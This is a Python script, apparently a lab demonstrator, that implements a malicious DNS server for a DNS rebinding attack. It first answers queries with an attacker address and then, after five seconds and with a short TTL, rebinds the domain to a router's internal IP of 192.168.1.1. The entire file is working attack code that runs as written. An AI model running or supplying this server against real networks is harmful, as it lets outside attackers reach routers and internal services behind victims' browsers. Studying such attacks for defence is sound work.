"""
DNS Rebinding Attack Demonstrator
Shows how a malicious DNS server can rebind to the router's internal IP
"""
import socket, threading, struct, time

TARGET_IP = "192.168.1.1"  # Router internal IP
REBIND_AFTER = 5           # seconds before rebinding

request_count = {}

def parse_dns_query(data):
    """Extract domain name from DNS query"""
    try:
        idx = 12
        parts = []
        while data[idx] != 0:
            length = data[idx]; idx += 1
            parts.append(data[idx:idx+length].decode()); idx += length
        return ".".join(parts)
    except: return "unknown"

def build_dns_response(data, ip):
    """Build a DNS response pointing to ip"""
    transaction_id = data[:2]
    flags = b'\x81\x80'
    qdcount = b'\x00\x01'
    ancount = b'\x00\x01'
    nscount = b'\x00\x00'
    arcount = b'\x00\x00'
    question = data[12:]
    end = question.index(b'\x00\x00\x01\x00\x01') + 5
    question = question[:end]
    answer = (
        b'\xc0\x0c'           # pointer to domain name
        b'\x00\x01'           # type A
        b'\x00\x01'           # class IN
        b'\x00\x00\x00\x0a'  # TTL = 10 seconds (short for rebinding)
        b'\x00\x04'           # rdlength
        + bytes(int(x) for x in ip.split('.'))
    )
    return transaction_id + flags + qdcount + ancount + nscount + arcount + question + answer

def dns_rebind_server():
    """Malicious DNS server that rebinds after TTL expires"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 53))
    print("[DNS-REBIND] Malicious DNS server listening on port 53", flush=True)
    print(f"[DNS-REBIND] Will rebind to {TARGET_IP} after {REBIND_AFTER}s", flush=True)
    start_time = time.time()
    while True:
        try:
            data, addr = s.recvfrom(512)
            domain = parse_dns_query(data)
            elapsed = time.time() - start_time
            if elapsed < REBIND_AFTER:
                # Phase 1: return attacker's own IP
                response_ip = "203.0.113.100"
                phase = "PHASE 1 - Attacker IP"
            else:
                # Phase 2: rebind to router internal IP
                response_ip = TARGET_IP
                phase = "PHASE 2 - REBINDING TO ROUTER!"
            print(f"[DNS-REBIND] Query for {domain} from {addr[0]} → {response_ip} ({phase})", flush=True)
            response = build_dns_response(data, response_ip)
            s.sendto(response, addr)
        except Exception as e:
            pass

if __name__ == "__main__":
    dns_rebind_server()
